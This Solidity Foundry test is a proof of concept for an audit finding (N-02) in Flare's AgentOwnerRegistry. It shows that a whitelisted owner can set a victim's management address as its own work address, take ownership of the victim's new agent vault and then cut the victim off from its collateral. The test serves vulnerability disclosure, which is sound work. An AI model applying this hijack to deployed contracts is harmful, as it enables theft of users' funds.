// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

import {Test} from "forge-std/Test.sol";
import {AgentOwnerRegistry} from "../../contracts/agentOwnerRegistry/implementation/AgentOwnerRegistry.sol";
import {AgentOwnerRegistryProxy} from "../../contracts/agentOwnerRegistry/implementation/AgentOwnerRegistryProxy.sol";
import {IGovernanceSettings} from "@flarenetwork/flare-periphery-contracts/flare/IGovernanceSettings.sol";

// N-02 (PoC parcial): AgentOwnerRegistry.setWorkAddress no impide usar como "work address" la direccion de
// administracion (management) de OTRO dueno whitelisted. Con eso:
//   - getManagementAddress(mB) == mA (atacante)
//   - AgentVaultManagementFacet.createAgentVault resuelve el dueno con _getManagementAddress(msg.sender):
//       ownerManagementAddress = registry.getManagementAddress(msg.sender) != 0 ? eso : msg.sender
//     => si B crea un vault desde mB, el vault queda a nombre de mA.
//   - B "sigue siendo dueno" solo mientras mA mantenga work(mA)=mB (Agents.isOwner), asi que tras depositar
//     colateral, A borra el work address y B pierde el control de su vault (A puede anunciar y retirar).
// Esta prueba ejerce el contrato real del registro y reproduce literalmente la resolucion de dueno del facet.
contract PoC_N02_WorkAddressHijack is Test {
    AgentOwnerRegistry reg;
    address gov = makeAddr("gov");
    address mA = makeAddr("attackerManagement");
    address mB = makeAddr("victimManagement");

    function setUp() public {
        AgentOwnerRegistry impl = new AgentOwnerRegistry();
        reg = AgentOwnerRegistry(address(new AgentOwnerRegistryProxy(
            address(impl), IGovernanceSettings(makeAddr("govSettings")), gov)));
        vm.startPrank(gov);
        reg.whitelistAndDescribeAgent(mA, "A", "", "", "");
        reg.whitelistAndDescribeAgent(mB, "B", "", "", "");
        vm.stopPrank();
    }

    // copia literal de AgentVaultManagementFacet._getManagementAddress
    function _getManagementAddress(address _ownerAddress) internal view returns (address) {
        address ownerManagementAddress = reg.getManagementAddress(_ownerAddress);
        return ownerManagementAddress != address(0) ? ownerManagementAddress : _ownerAddress;
    }

    // copia literal de Agents.isOwner
    function _isOwner(address _ownerManagementAddress, address _address) internal view returns (bool) {
        return _address == _ownerManagementAddress || _address == reg.getWorkAddress(_ownerManagementAddress);
    }

    function test_attackerPoisonsVictimManagementAddress() public {
        // A (whitelisted) pone como su work address la direccion de administracion de B: no hay ningun chequeo
        vm.prank(mA);
        reg.setWorkAddress(mB);
        assertEq(reg.getManagementAddress(mB), mA, "mB ahora resuelve a mA");

        // B crea un agent vault desde su direccion de administracion: el facet guarda ownerManagementAddress = mA
        address ownerOfNewVault = _getManagementAddress(mB);
        assertEq(ownerOfNewVault, mA, "el vault nuevo de B queda a nombre de A");
        assertTrue(_isOwner(ownerOfNewVault, mB), "B parece dueno mientras A lo permita (deposita colateral)");

        // A quita el work address: B pierde el control del vault (y de su colateral)
        vm.prank(mA);
        reg.setWorkAddress(address(0));
        assertFalse(_isOwner(ownerOfNewVault, mB), "B ya no es dueno");
        assertTrue(_isOwner(ownerOfNewVault, mA), "A controla el vault que B fondeo");

        // B no puede deshacerlo por su cuenta: su propio setWorkAddress no toca workToMgmtAddress[mB]
        vm.prank(mA);
        reg.setWorkAddress(mB);
        vm.prank(mB);
        reg.setWorkAddress(makeAddr("victimWork"));
        assertEq(reg.getManagementAddress(mB), mA, "mB sigue envenenada");
    }
}
